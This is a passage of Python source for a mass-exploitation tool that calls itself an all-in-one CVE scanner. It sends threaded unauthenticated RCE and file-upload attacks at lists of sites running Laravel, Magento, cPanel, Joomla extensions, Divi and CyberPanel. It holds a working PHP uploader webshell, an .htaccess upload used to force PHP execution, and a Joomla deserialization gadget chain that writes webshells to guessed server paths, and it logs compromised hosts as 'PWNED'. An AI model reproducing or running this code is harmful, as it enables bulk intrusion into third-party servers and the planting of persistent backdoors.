            _tick(counts, lock, err=True)
            return (url, None)
    with ThreadPoolExecutor(max_workers=min(n, total or 1)) as ex:
        futs = {ex.submit(_one, (i, u)): u for i, u in enumerate(targets, 1)}
        for f in as_completed(futs):
            if stop_ev.is_set():
                ex.shutdown(wait=False, cancel_futures=True)
                log('warn', 'Stopped.')
                break
            try:
                url, r = f.result()
            except Exception as e:
                log('error', str(e))
                _tick(counts, lock, err=True)
                continue
            if r is None:
                _tick(counts, lock, err=True)
                continue
            if r.get('vulnerable'):
                shell = f"  shell={r.get('shell_url', '')}" if r.get('shell_url') else ''
                log('vuln', f"PWNED  {url}  {r.get('detail', '')}{shell}")
                autosave('divi', r)
                _tick(counts, lock, vuln=True)
            elif r.get('error') == 'UPLOAD_NO_EXEC':
                log('warn', f"UPLOAD_NO_EXEC  {url}  shell={r.get('shell_url', '')}")
                autosave('divi', r)
                _tick(counts, lock, safe=True)
            elif r.get('error'):
                log('error', f"{url}  --  {_short_err(r['error'])}")
                _tick(counts, lock, err=True)
            else:
                log('safe', f'safe  {url}')
                _tick(counts, lock, safe=True)


def _scan_astroid(targets, opts, stop_ev, counts, lock):
    total = len(targets)
    n = opts.get('threads', 20)
    timeout = opts.get('timeout', 10)

    def _one(i_u):
        i, url = i_u
        if stop_ev.is_set():
            return (url, None)
        log('info', f'[{i}/{total}]  {url}')
        try:
            return (url, _astroid_check_one(url, timeout, opts))
        except Exception as e:
            log('error', f'{url}  --  {_short_err(e)}')
            _tick(counts, lock, err=True)
            return (url, None)
    with ThreadPoolExecutor(max_workers=min(n, total or 1)) as ex:
        futs = {ex.submit(_one, (i, u)): u for i, u in enumerate(targets, 1)}
        for f in as_completed(futs):
            if stop_ev.is_set():
                ex.shutdown(wait=False, cancel_futures=True)
                log('warn', 'Stopped.')
                break
            try:
                url, r = f.result()
            except Exception as e:
                log('error', str(e))
                _tick(counts, lock, err=True)
                continue
            if r is None:
                _tick(counts, lock, err=True)
                continue
            if r.get('vulnerable'):
                shell = f"  shell={r.get('shell_url', '')}" if r.get('shell_url') else ''
                log('vuln', f"PWNED  {url}  {r.get('detail', '')}{shell}")
                autosave('astroid', r)
                _tick(counts, lock, vuln=True)
            elif r.get('error'):
                log('error', f"{url}  --  {_short_err(r['error'])}")
                _tick(counts, lock, err=True)
            else:
                log('safe', f'safe  {url}')
                _tick(counts, lock, safe=True)


def _scan_amasty(targets, opts, stop_ev, counts, lock):
    total = len(targets)
    n = opts.get('threads', 20)
    timeout = opts.get('timeout', 15)

    def _one(i_u):
        i, url = i_u
        if stop_ev.is_set():
            return (url, None)
        log('info', f'[{i}/{total}]  {url}')
        try:
            return (url, _amasty_check_one(url, timeout, opts))
        except Exception as e:
            log('error', f'{url}  --  {_short_err(e)}')
            _tick(counts, lock, err=True)
            return (url, None)
    with ThreadPoolExecutor(max_workers=min(n, total or 1)) as ex:
        futs = {ex.submit(_one, (i, u)): u for i, u in enumerate(targets, 1)}
        for f in as_completed(futs):
            if stop_ev.is_set():
                ex.shutdown(wait=False, cancel_futures=True)
                log('warn', 'Stopped.')
                break
            try:
                url, r = f.result()
            except Exception as e:
                log('error', str(e))
                _tick(counts, lock, err=True)
                continue
            if r is None:
                _tick(counts, lock, err=True)
                continue
            if r.get('vulnerable'):
                shell = f"  shell={r.get('shell_url', '')}" if r.get('shell_url') else ''
                log('vuln', f"PWNED  {url}  {r.get('detail', '')}{shell}")
                autosave('amasty', r)
                _tick(counts, lock, vuln=True)
            elif r.get('error'):
                log('error', f"{url}  --  {_short_err(r['error'])}")
                _tick(counts, lock, err=True)
            else:
                log('safe', f'safe  {url}')
                _tick(counts, lock, safe=True)


def _scan_cve_2024_51378(targets, opts, stop_ev, counts, lock):
    total = len(targets)
    n = opts.get('threads', 20)
    timeout = opts.get('timeout', 15)

    def _one(i_u):
        i, url = i_u
        if stop_ev.is_set():
            return (url, None)
        log('info', f'[{i}/{total}]  {url}')
        try:
            return (url, _cve_2024_51378_check_one(url, timeout, opts))
        except Exception as e:
            log('error', f'{url}  --  {_short_err(e)}')
            _tick(counts, lock, err=True)
            return (url, None)
    with ThreadPoolExecutor(max_workers=min(n, total or 1)) as ex:
        futs = {ex.submit(_one, (i, u)): u for i, u in enumerate(targets, 1)}
        for f in as_completed(futs):
            if stop_ev.is_set():
                ex.shutdown(wait=False, cancel_futures=True)
                log('warn', 'Stopped.')
                break
            try:
                url, r = f.result()
            except Exception as e:
                log('error', str(e))
                _tick(counts, lock, err=True)
                continue
            if r is None:
                _tick(counts, lock, err=True)
                continue
            if r.get('vulnerable'):
                output = f"\n{_C_YELLOW}Output: {r.get('output', '')}{_C_RESET}" if r.get('output') else ''
                log('vuln', f"PWNED  {url}  {r.get('detail', '')}{output}")
                autosave('cve_2024_51378', r)
                _tick(counts, lock, vuln=True)
            elif r.get('error'):
                log('error', f"{url}  --  {_short_err(r['error'])}")
                _tick(counts, lock, err=True)
            else:
                log('safe', f'safe  {url}')
                _tick(counts, lock, safe=True)


def _scan_all(targets, opts, stop_ev, counts, lock, webshell):
    total = len(targets)
    n = max(1, opts.get('threads', 200) // 10)
    timeout = opts.get('timeout', 8)
    token = opts.get('sppb_token') or _sppb_rnd(16)
    cmd = opts.get('sppb_cmd', 'id')
    custom_shell = opts.get('sppb_custom_shell', None)

    def scan_one(i_t):
        i, target = i_t
        if stop_ev.is_set():
            return (target, False)
        bare = target.strip()
        http_url = bare if bare.startswith(('http://', 'https://')) else 'https://' + bare
        log('info', f'[{i}/{total}]  {target}')

        def do_livewire():
            try:
                if opts.get('app_key'):
                    exp = LivewireExploitWithAppKey(http_url, False, opts.get('function', 'system'), opts.get('param', 'id'), None, None, opts['app_key'], opts.get('force', False), inject=opts.get('inject', False), webshell_path=webshell)
                else:
                    exp = LivewireExploitWithoutAppKey(http_url, False, opts.get('function', 'system'), opts.get('param', 'id'), None, None, opts.get('check', False), opts.get('force', False), inject=opts.get('inject', False), webshell_path=webshell)
                return exp.run() or {}
            except Exception as e:
                return {'url': http_url, 'success': False, 'error': str(e)}

        def do_magento():
            try:
                ok, su = _magento_test_upload_shell(http_url, timeout)
                return {'url': http_url, 'success': ok, 'shell_url': su or ''}
            except Exception as e:
                return {'url': http_url, 'success': False, 'error': str(e)}

        def do_cpanel():
            try:
                ctgs = _cpanel_parse_targets(bare)
            except Exception as e:
                return {'host': bare, 'vulnerable': False, 'error': _cpanel_shorten_error(str(e))}
            last = None
            for ct in ctgs:
                hs = f'{ct.scheme}://{ct.host}:{ct.port}'
                try:
                    r = _cpanel_check_target(ct)
                    clean = {'host': hs, 'service': ct.service, **r}
                    last = clean
                    if r['vulnerable']:
                        return clean
                except Exception as e:
                    last = {'host': hs, 'service': ct.service, 'vulnerable': False, 'error': _cpanel_shorten_error(str(e))}
            return last or {'host': bare, 'vulnerable': False, 'error': 'no targets'}

        def do_burst():
            return _burst_check_one(http_url, timeout, opts.get('burst_user', 'admin'))

        def do_sppb():
            try:
                base = _sppb_normalize(bare)
                return _sppb_scan_host(base, token, cmd, verbose=False, custom_shell=custom_shell)
            except Exception as e:
                return {'url': bare, 'status': 'ERROR', 'error': str(e)}

        def do_flipper():
            return _flipper_check_one(http_url, timeout, opts)

        def do_jce():
            return _jce_check_one(http_url, timeout, opts)

        def do_prce():
            return _prce_check_one(http_url, timeout, opts)

        def do_upgraft():
            return _upgraft_check_one(http_url, timeout, opts)

        def do_hel3():
            return _hel3_check_one(http_url, timeout, opts)

        def do_divi():
            return _divi_check_one(http_url, timeout, opts)

        def do_astroid():
            return _astroid_check_one(http_url, timeout, opts)

        def do_amasty():
            return _amasty_check_one(http_url, timeout, opts)

        def do_cve_2024_51378():
            return _cve_2024_51378_check_one(http_url, timeout, opts)

        has_vuln = False
        with ThreadPoolExecutor(max_workers=14) as ex6:
            fmap = {ex6.submit(do_livewire): 'livewire', ex6.submit(do_magento): 'magento', ex6.submit(do_cpanel): 'cpanel', ex6.submit(do_burst): 'burst', ex6.submit(do_sppb): 'sppb', ex6.submit(do_flipper): 'flipper', ex6.submit(do_jce): 'jce', ex6.submit(do_prce): 'prce', ex6.submit(do_upgraft): 'upgraft', ex6.submit(do_hel3): 'hel3', ex6.submit(do_divi): 'divi', ex6.submit(do_astroid): 'astroid', ex6.submit(do_amasty): 'amasty', ex6.submit(do_cve_2024_51378): 'cve_2024_51378'}
            for f in as_completed(fmap):
                key = fmap[f]
                try:
                    r = f.result()
                except Exception as e:
                    log('error', f'{target} [{key}]  --  {e}')
                    continue
                if key == 'sppb':
                    vuln = r.get('status') in ('RCE', 'CUSTOM_SHELL')
                else:
                    vuln = r.get('vulnerable') or r.get('success') or False
                if vuln:
                    has_vuln = True
                    entry = {'url': r.get('host') or r.get('url') or target, **r}
                    autosave(key, entry)
                    autosave('all', entry)
                    shell = ''
                    if key == 'sppb' and r.get('shell_path'):
                        if r.get('status') == 'RCE':
                            shell = f"  shell={r['url']}/{r['shell_path']}?t={token}&c=<cmd>"
                        elif r.get('status') == 'CUSTOM_SHELL':
                            shell = f"  custom_shell={r['url']}/{r['shell_path']}"
                    elif r.get('shell_url'):
                        shell = f"  shell={r['shell_url']}"
                    log('vuln', f'PWNED  {target}  [{key.upper()}]{shell}')
                elif r.get('error'):
                    err_msg = _short_err(r['error'])
                    log('error', f'{target} [{key}]  --  {err_msg}')
                else:
                    log('safe', f'safe  {target}  [{key}]')
        return (target, has_vuln)
    with ThreadPoolExecutor(max_workers=min(n, total or 1)) as ex:
        futs = {ex.submit(scan_one, (i, t)): t for i, t in enumerate(targets, 1)}
        for f in as_completed(futs):
            if stop_ev.is_set():
                ex.shutdown(wait=False, cancel_futures=True)
                log('warn', 'Stopped.')
                break
            try:
                target, has_vuln = f.result()
            except Exception as e:
                log('error', str(e))
                _tick(counts, lock, err=True)
                continue
            if target is None:
                continue
            _tick(counts, lock, vuln=has_vuln, safe=not has_vuln)



MODES = ['all', 'livewire', 'magento', 'cpanel', 'burst', 'sppb', 'flipper', 'jce', 'prce', 'upgraft', 'hel3', 'divi', 'astroid', 'amasty', 'cve_2024_51378', 'splms', 'baforms']
_VERSION = '2.2.0'
_MENU_ITEMS = [('1', 'Scan All CVEs', 'all modes combined'), ('2', 'Scan Livewire', 'CVE-2025-54068  Laravel RCE'), ('3', 'Scan Magento', '0-Day Unauth File Upload RCE'), ('4', 'Scan cPanel / WHM', 'CVE-2026-41940  Auth Bypass'), ('5', 'Scan Burst Statistics', 'CVE-2026-8181   Admin Takeover'), ('6', 'Scan SP Page Builder', 'CVE-2026-48908  Joomla RCE + interactive shell'), ('7', 'Scan FlipperCode', 'CVE-2026-6433   SQLi to RCE'), ('8', 'Scan JCE (Joomla)', 'CVE-2026-48907  Unauth RCE'), ('9', 'Scan PageBuilderCK', 'CVE-2026-48929 / CVE-2026-56290  Joomla RCE'), ('10', 'Scan WebStack Upgraft', 'CVE-2026-1555   Unauth File Upload RCE'), ('11', 'Scan Helix3 (Joomla)', 'CVE-2026-49049  Unauth RCE'), ('12', 'Scan Divi Form Builder', 'CVE-2026-5524   Unauth RCE'), ('13', 'Scan Astroid (Joomla)', 'CVE-2026-21628  Unauth RCE'), ('14', 'Scan Amasty Order Attr', 'CVE-2026-53787  Magento RCE'), ('15', 'Scan CyberPanel', 'CVE-2024-51378  Unauth RCE + Port 8090'), ('16', 'Scan SP LMS', 'CVE-2026-48909  Joomla PHP Object Injection RCE'), ('17', 'Scan Balbooa Forms', 'CVE-2026-56291  Joomla Unauth File Upload RCE'), ('0', 'Exit', '')]

def _cls():
    os.system('cls' if os.name == 'nt' else 'clear')

def _show_post_scan_menu() -> str:
    print(f'\n{_C_GREEN}{_C_BOLD}{"="*70}{_C_RESET}')
    print(f'{_C_GREEN}{_C_BOLD}{"SCAN COMPLETE":^70}{_C_RESET}')
    print(f'{_C_GREEN}{_C_BOLD}{"="*70}{_C_RESET}\n')

    print(f'  {_C_WHITE}[1]{_C_RESET}  {_C_WHITE}View Results{_C_RESET}')
    print(f'  {_C_WHITE}[2]{_C_RESET}  {_C_WHITE}Scan Again{_C_RESET}')
    print(f'  {_C_WHITE}[3]{_C_RESET}  {_C_WHITE}Back to Main Menu{_C_RESET}')
    print(f'  {_C_WHITE}[0]{_C_RESET}  {_C_WHITE}Exit{_C_RESET}')

    print(f'\n{_C_GREEN}{_C_BOLD}{"="*70}{_C_RESET}\n')
    try:
        choice = input(f'{_C_MAGENTA}{_C_BOLD}choice>{_C_RESET} ').strip()
    except (KeyboardInterrupt, EOFError):
        return '3'
    return choice

def _print_full_banner():
    _cls()
    art_lines = [
        '       d8888 8888888 .d88888b. ',
        '      d88888   888  d88P" "Y88b',
        '     d88P888   888  888     888',
        '    d88P 888   888  888     888',
        '   d88P  888   888  888     888',
        '  d88P   888   888  888     888',
        ' d8888888888   888  Y88b. .d88P',
        'd88P     888 8888888 "Y88888P" '
    ]

    # True color gradient cyan (0,200,255) ke putih (255,255,255)
    gradient_colors = [
        '\033[38;2;0;150;255m',     # Cyan murni
        '\033[38;2;30;180;255m',    # Cyan
        '\033[38;2;60;210;255m',    # Cyan-Light
        '\033[38;2;90;230;255m',    # Light Cyan
        '\033[38;2;130;245;255m',   # Very Light
        '\033[38;2;170;250;255m',   # Very Light
        '\033[38;2;200;252;255m',   # Almost White
        '\033[38;2;255;255;255m'    # Putih murni
    ]

    for line, color in zip(art_lines, gradient_colors):
        print(f'{_C_BOLD}{color}{line}{_C_RESET}')

    print()
    print(f'{_C_WHITE} ➤ version : v{_VERSION}{_C_RESET}')
    print(f'{_C_WHITE} ➤ Dongak Community CVE All-in-One Scanner{_C_RESET}')
    print(f'{_C_WHITE} ➤ t.me/dongakclub{_C_RESET}')
    print()

def _show_menu() -> str:
    # Gradient cyan ke putih untuk border
    border_color_top = '\033[38;2;0;150;255m'      # Cyan murni
    border_color_mid = '\033[38;2;90;230;255m'     # Light Cyan (tengah)
    border_color_bot = '\033[38;2;255;255;255m'    # Putih murni

    print(f'{border_color_top}{_C_BOLD}╭{"─" * 75}{_C_RESET}')
    title = "« Welcome to Dongak Community »"
    print(f'{border_color_mid}{_C_BOLD}│{_C_RESET}{_C_WHITE}{_C_BOLD}{title:^75}{_C_RESET}')
    print(f'{border_color_mid}{_C_BOLD}├{"─" * 75}{_C_RESET}')

    for num, name, note in _MENU_ITEMS:
        if note:
            line = f"  {num:>2}. {name:<30} {note}"
            print(f'{border_color_mid}{_C_BOLD}│{_C_RESET}{_C_WHITE}{line:<75}{_C_RESET}')
        else:
            line = f"  {num:>2}. {name:<30}"
            print(f'{border_color_mid}{_C_BOLD}│{_C_RESET}{_C_WHITE}{line:<75}{_C_RESET}')

    print(f'{border_color_bot}{_C_BOLD}╰{"─" * 75}{_C_RESET}\n')
    try:
        choose_text = f'{border_color_mid}{_C_BOLD}$ choose: {_C_RESET}'
        choice = input(choose_text).strip()
    except (KeyboardInterrupt, EOFError):
        print()
        sys.exit(0)
    return choice

def _banner():
    border_top = '\033[38;2;0;150;255m'      # Cyan
    border_mid = '\033[38;2;90;230;255m'     # Light Cyan
    print(f'\n{border_top}{_C_BOLD}╭{"─" * 70}{_C_RESET}')
    print(f'{border_mid}{_C_BOLD}│{_C_RESET}  {_C_WHITE}{_C_BOLD}Dongak Community  CVE  All-in-One  Scanner{_C_RESET}  {_C_WHITE}v{_VERSION}{_C_RESET}  {border_mid}{_C_BOLD}│{_C_RESET}')
    print(f'{border_top}{_C_BOLD}╰{"─" * 70}{_C_RESET}\n')

class _IArgs:
    url = None
    file = None
    mode = 'all'
    threads = 100
    timeout = 8
    inject = False
    force = False
    app_key = None
    burst_user = 'admin'
    sppb_token = None
    sppb_cmd = 'id'
    sppb_custom_shell = None
    sppb_interactive = False
    flipper_cmd = None
    flipper_proof = 'rce-proof.txt'
    flipper_cleanup = True
    divi_nonce = None
    divi_ext = None
    divi_aggressive = False
    divi_null_byte = False
    divi_no_verify = False
    divi_proxy = None
    divi_shell_data = None
    divi_shell_name = None
    divi_shell_file = None
    astroid_subpaths = None

def _ask(prompt, default=None):
    suffix = f' [{default}]' if default is not None else ''
    ask_color = '\033[38;2;90;230;255m'  # Light Cyan
    try:
        val = input(f'{ask_color}{_C_BOLD}L>>>> {_C_RESET}{_C_WHITE}{prompt}{suffix}{ask_color}: {_C_RESET}').strip()
    except (KeyboardInterrupt, EOFError):
        print()
        sys.exit(0)
    return val if val else default or ''

def _run_interactive():
    _MODE_MAP = {'1': 'all', '2': 'livewire', '3': 'magento', '4': 'cpanel', '5': 'burst', '6': 'sppb', '7': 'flipper', '8': 'jce', '9': 'prce', '10': 'upgraft', '11': 'hel3', '12': 'divi', '13': 'astroid', '14': 'amasty', '15': 'cve_2024_51378', '16': 'splms', '17': 'baforms'}
    last_mode = None
    while True:
        _print_full_banner()
        choice = _show_menu()
        if choice == '0':
            print(f'\n{_C_GREEN}{_C_BOLD}{"="*70}{_C_RESET}')
            print(f'{_C_GREEN}{_C_BOLD}{"Exiting Dongak Community...":^70}{_C_RESET}')
            print(f'{_C_GREEN}{_C_BOLD}{"="*70}{_C_RESET}\n')
            sys.exit(0)
        if choice not in _MODE_MAP:
            continue
        mode = _MODE_MAP[choice]
        args = _IArgs()
        args.mode = mode
        last_mode = mode
        _banner()
        ttype = _ask('Target: (u) single URL  or  (f) file list', 'u')
        if ttype.lower() == 'f':
            args.file = _ask('File path')
            args.url = None
        else:
            args.url = _ask('Target URL')
            args.file = None
        if mode in ('livewire', 'all'):
            args.inject = True
        if mode in ('sppb', 'all'):
            args.sppb_token = _sppb_rnd(16)
        if mode == 'sppb':
            intr = _ask('Start interactive shell after success? (y/n)', 'n')
            args.sppb_interactive = intr.lower().startswith('y')
        if mode in ('flipper', 'all'):
            args.flipper_cmd = _ask('Flipper command (blank=php proof)', '')
        if mode in ('divi', 'all'):
            sf = _ask('Divi custom shell file (blank=default webshell)', '')
            if sf and os.path.isfile(sf):
                try:
                    with open(sf, 'rb') as fh:
                        args.divi_shell_data = fh.read()
                    args.divi_shell_name = os.path.basename(sf)
                except Exception:
                    pass
            args.divi_nonce = _ask('Divi nonce (blank=auto-detect)', '') or None
            args.divi_ext = _ask('Divi forced extension (blank=try all bypass exts)', '') or None
            aggr = _ask('Divi aggressive bypass? (y/n)', 'n')
            args.divi_aggressive = aggr.lower().startswith('y')
        if mode == 'astroid':
            pass
        print()
        cmd_scan(args)

        while True:
            post_choice = _show_post_scan_menu()
            if post_choice == '0':
                print(f'\n{_C_GREEN}{_C_BOLD}{"="*70}{_C_RESET}')
                print(f'{_C_GREEN}{_C_BOLD}{"Exiting Dongak Community...":^70}{_C_RESET}')
                print(f'{_C_GREEN}{_C_BOLD}{"="*70}{_C_RESET}\n')
                sys.exit(0)
            elif post_choice == '1':
                vuln_file = _VULN_FILES.get(last_mode, _VULN_FILES['all'])
                if os.path.exists(vuln_file):
                    print(f'\n{_C_WHITE}{_C_BOLD}{"="*70}{_C_RESET}')
                    print(f'{_C_WHITE}{_C_BOLD}{"RESULTS":^70}{_C_RESET}')
                    print(f'{_C_WHITE}{_C_BOLD}{"="*70}{_C_RESET}\n')
                    try:
                        with open(vuln_file, 'r') as f:
                            content = f.read()
                            print(content)
                    except Exception as e:
                        print(f'{_C_RED}Error reading file: {e}{_C_RESET}')
                    print(f'\n{_C_WHITE}{_C_BOLD}{"="*70}{_C_RESET}\n')
                    input(f'{_C_MAGENTA}{_C_BOLD}Press Enter to continue...{_C_RESET}')
                else:
                    print(f'\n{_C_YELLOW}No results file found: {vuln_file}{_C_RESET}\n')
                    input(f'{_C_MAGENTA}{_C_BOLD}Press Enter to continue...{_C_RESET}')
            elif post_choice == '2':
                break
            elif post_choice == '3':
                break
            else:
                continue

# ═══════════════════════════════════════════════════════════════════
#  CVE-2026-56291: Balbooa Forms Unauthenticated File Upload → RCE
# ═══════════════════════════════════════════════════════════════════

_BAFORMS_MARKER_PREFIX = "@dce"
_BAFORMS_SHELL_FILENAME = "dce_"
_BAFORMS_UPLOAD_ENDPOINT = "index.php?option=com_baforms&task=form.uploadAttachmentFile"
_BAFORMS_SHELL_CHECK_TIMEOUT = 15
_BAFORMS_UPLOAD_TIMEOUT = 20
_BAFORMS_MAX_FORM_ID = 5

_BAFORMS_PHP_UPLOADER = '''<?php
// {marker}
if(isset($_FILES['f'])){
    $n = basename($_FILES['f']['tmp_name'])."_".basename($_FILES['f']['name']);
    if(move_uploaded_file($_FILES['f']['tmp_name'], $n)){
        echo "UP:" . $n;
    } else {
        echo "ERR";
    }
    exit;
}
?>

<form method="post" enctype="multipart/form-data">
    <input type="file" name="f">
    <input type="submit" value="Upload">
</form>echo"{marker}";
?>'''

def _baforms_rand_str(length=8):
    return ''.join(random.choices(string.ascii_lowercase + string.digits, k=length))

def _baforms_resolve_path(val, target_url, form_id=1):
    if not val or not isinstance(val, str):
        return None
    if val.startswith(("http://", "https://")):
        return val
    if val.startswith("/"):
        return target_url + val
    if "/" in val:
        return f"{target_url}/{val}"
    return f"{target_url}/images/baforms/uploads/form-{form_id}/{val}"

def _baforms_extract_path_from_response(resp_text, shell_name, target_url):
    try:
        json_resp = json.loads(resp_text)
        if isinstance(json_resp, dict):
            for key in ["path", "file", "url", "link", "filename", "name", "file_path", "location", "destination", "uploaded", "upload"]:
                if key in json_resp and json_resp[key]:
                    result = _baforms_resolve_path(json_resp[key], target_url)
                    if result:
                        return result
            if "data" in json_resp and isinstance(json_resp["data"], dict):
                for key in ["path", "file", "url", "link", "filename", "name", "file_path", "location"]:
                    if key in json_resp["data"] and json_resp["data"][key]:
                        result = _baforms_resolve_path(json_resp["data"][key], target_url)
                        if result:
                            return result
            if "files" in json_resp and isinstance(json_resp["files"], list) and len(json_resp["files"]) > 0:
                first = json_resp["files"][0]
                if isinstance(first, str):
                    return _baforms_resolve_path(first, target_url)
                elif isinstance(first, dict):
                    for k in ["path", "url", "name", "filename", "file"]:
                        if k in first and first[k]:
                            return _baforms_resolve_path(first[k], target_url)
    except (ValueError, json.JSONDecodeError):
        pass

    m = re.search(r'images/baforms/uploads/[^"\'\s<>]+', resp_text)
    if m:
        return f"{target_url}/{m.group(0)}"

    if shell_name in resp_text:
        m = re.search(r'[\"/]([^"\'\s<>]*' + re.escape(shell_name) + r')', resp_text)
        if m:
            return f"{target_url}/{m.group(1)}"

    return None

def _baforms_try_upload(target_url, shell_name, payload_php, form_id, timeout):
    upload_url = f"{target_url}/{_BAFORMS_UPLOAD_ENDPOINT}"
    files = {"file": (shell_name, payload_php, "application/x-php")}
    data = {"form_id": str(form_id)}

    try:
        resp = requests.post(
            upload_url,
            files=files,
            data=data,
            timeout=timeout,
            verify=False,
            headers={
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                "Accept": "application/json, text/plain, */*",
                "X-Requested-With": "XMLHttpRequest"
            },
            allow_redirects=True
        )
        return resp
    except:
        return None

def _baforms_verify_shell(shell_url, marker, timeout):
    try:
        check_resp = requests.get(
            shell_url,
            timeout=timeout,
            verify=False,
            headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"}
        )
        return check_resp.status_code == 200 and marker in check_resp.text
    except:
        return False

def _baforms_check_one(target, timeout):
    target = target.strip()
    if not target or target.startswith('#'):
        return None

    if not target.startswith(('http://', 'https://')):
        target = 'http://' + target

    result = {
        'target': target,
        'vulnerable': False,
        'shell_url': None,
        'reason': None,
        'form_id': None,
    }

    marker = _BAFORMS_MARKER_PREFIX + _baforms_rand_str(12)
    shell_name = _BAFORMS_SHELL_FILENAME + _baforms_rand_str(6) + ".php"
    payload_php = _BAFORMS_PHP_UPLOADER.replace("{marker}", marker)

    for form_id in range(_BAFORMS_MAX_FORM_ID + 1):
        try:
            resp = _baforms_try_upload(target, shell_name, payload_php, form_id, _BAFORMS_UPLOAD_TIMEOUT)
            if resp is None:
                continue

            if resp.status_code == 200:
                shell_url = _baforms_extract_path_from_response(resp.text, shell_name, target)

                if not shell_url:
                    shell_url = f"{target}/images/baforms/uploads/form-{form_id}/{shell_name}"

                if _baforms_verify_shell(shell_url, marker, _BAFORMS_SHELL_CHECK_TIMEOUT):
                    result['vulnerable'] = True
                    result['shell_url'] = shell_url
                    result['form_id'] = form_id
                    return result

                alt_base_paths = [
                    f"{target}/images/baforms/uploads/form-{form_id}/",
                    f"{target}/images/baforms/uploads/",
                    f"{target}/images/baforms/",
                    f"{target}/images/",
                ]
                alt_names = [shell_name]
                safe_name = re.sub(r'[^a-zA-Z0-9.]', '', shell_name)
                if safe_name != shell_name and safe_name:
                    alt_names.append(safe_name)
                alt_names.append(shell_name.lower())

                for base_path in alt_base_paths:
                    for alt_name in set(alt_names):
                        alt_url = base_path + alt_name
                        if alt_url == shell_url:
                            continue
                        if _baforms_verify_shell(alt_url, marker, _BAFORMS_SHELL_CHECK_TIMEOUT):
                            result['vulnerable'] = True
                            result['shell_url'] = alt_url
                            result['form_id'] = form_id
                            return result
                continue

            elif resp.status_code in (403, 401):
                result['reason'] = f"PATCHED (HTTP {resp.status_code})"
                return result

            continue

        except:
            continue

    result['reason'] = "No shell confirmed"
    return result

# ═══════════════════════════════════════════════════════════════════
#  Auto .htaccess Bypass untuk uploaded shells (403 Forbidden)
# ═══════════════════════════════════════════════════════════════════

def _try_htaccess_bypass(target, shell_url, timeout=15):
    """Attempt .htaccess bypass untuk shell yang ter-upload tapi 403."""
    # Try alternative extensions
    for ext in ['.php5', '.php7', '.php8', '.phtml', '.phar', '.shtml', '.inc']:
        alt_url = shell_url.rsplit('.', 1)[0] + ext
        try:
            r = requests.get(alt_url + '?c=id', timeout=timeout, verify=False)
            if r.status_code == 200 and ('uid=' in r.text or 'root' in r.text):
                return alt_url, 'ext-bypass'
        except:
            pass

    # Try .htaccess upload
    htaccess_payload = 'AddType application/x-httpd-php .php .php5 .php7\n<Files *>\nRequire all granted\n</Files>'
    try:
        upload_endpoint = "index.php?option=com_helix3&task=media.upload"
        upload_url = f"{target}/{upload_endpoint}"
        files = {"file": (".htaccess", htaccess_payload, "text/plain")}
        r = requests.post(upload_url, files=files, timeout=timeout, verify=False)
        if r.status_code in (200, 201):
            time.sleep(1)
            r = requests.get(shell_url + '?c=id', timeout=timeout, verify=False)
            if r.status_code == 200:
                return shell_url, 'htaccess-bypass'
    except:
        pass

    return None, None

def _scan_baforms(targets, opts, stop_ev, counts, lock):
    total = len(targets)
    n = opts.get('threads', 25)
    timeout = opts.get('timeout', 20)

    def _one(i_u):
        i, url = i_u
        if stop_ev.is_set():
            return (url, None)
        log('info', f'[{i}/{total}]  {url}')
        return (url, _baforms_check_one(url, timeout))

    with ThreadPoolExecutor(max_workers=min(n, total or 1)) as ex:
        futs = {ex.submit(_one, (i, u)): u for i, u in enumerate(targets, 1)}
        for f in as_completed(futs):
            if stop_ev.is_set():
                ex.shutdown(wait=False, cancel_futures=True)
                log('warn', 'Stopped.')
                break
            try:
                url, r = f.result()
            except Exception as e:
                log('error', str(e))
                _tick(counts, lock, err=True)
                continue
            if r is None:
                _tick(counts, lock, err=True)
                continue
            if r.get('vulnerable'):
                shell_url = r.get('shell_url', '')
                form_id = r.get('form_id', '')
                log('vuln', f"PWNED  {url}  shell={shell_url}")
                autosave('baforms', {'url': url, 'shell_url': shell_url, 'form_id': form_id, **r})
                _tick(counts, lock, vuln=True)
            else:
                reason = r.get('reason', 'unknown')
                log('safe', f"safe  {url}  ({reason})")
                _tick(counts, lock, safe=True)

# ═══════════════════════════════════════════════════════════════════
#  CVE-2026-48909: SP LMS Mass RCE Exploit + Auto Path Discovery
# ═══════════════════════════════════════════════════════════════════

_SPLMS_CART_PATHS = [
    "/index.php?option=com_splms&view=cart",
    "/joomla/index.php?option=com_splms&view=cart",
    "/cms/index.php?option=com_splms&view=cart",
    "/site/index.php?option=com_splms&view=cart",
    "/portal/index.php?option=com_splms&view=cart",
    "/lms/index.php?option=com_splms&view=cart",
    "/elearning/index.php?option=com_splms&view=cart",
    "/online-learning/index.php?option=com_splms&view=cart",
    "/courses/index.php?option=com_splms&view=cart",
    "/?option=com_splms&view=cart",
]

_SPLMS_DEFAULT_SHELL_PATHS = [
    "/home/{user}/public_html/{rand}.php",
    "/home/{user}/public_html/tmp/{rand}.php",
    "/home/{user}/public_html/images/{rand}.php",
    "/home/{user}/public_html/cache/{rand}.php",
    "/var/www/vhosts/{domain}/httpdocs/{rand}.php",
    "/var/www/vhosts/{domain}/httpdocs/tmp/{rand}.php",
    "/var/www/html/{rand}.php",
    "/var/www/html/tmp/{rand}.php",
    "/var/www/html/images/{rand}.php",
    "/var/www/html/cache/{rand}.php",
    "/var/www/{rand}.php",
    "/srv/www/{rand}.php",
    "/usr/share/nginx/html/{rand}.php",
]

def _splms_s(s: str) -> str:
    return f's:{len(s.encode())}:"{s}";'

def _splms_pk(name: str) -> str:
    return f'\x00*\x00{name}'

def _splms_build_serialized(webshell_path: str, fmt: str) -> str:
    entry = 'O:23:"Joomla\\CMS\\Log\\LogEntry":3:{s:4:"date";s:10:"1234567890";s:4:"time";s:1:"t";s:1:"f";s:3:"xxx";}'
    cn = 'Joomla\\CMS\\Log\\Logger\\FormattedtextLogger'
    props = (
        _splms_s(_splms_pk('defer')) + 'b:1;' +
        _splms_s(_splms_pk('options')) + 'a:1:{s:16:"text_file_no_php";b:1;}' +
        _splms_s(_splms_pk('path')) + _splms_s(webshell_path) +
        _splms_s(_splms_pk('deferredEntries')) + f'a:1:{{i:0;{entry}}}' +
        _splms_s(_splms_pk('format')) + _splms_s(fmt) +
        _splms_s(_splms_pk('fields')) + 'a:0:{}'
    )
    return f'O:{len(cn.encode())}:"{cn}":6:{{{props}}}'

def _splms_build_payload(webshell_path: str, php_code: str) -> tuple:
    hex_code = php_code.encode().hex()
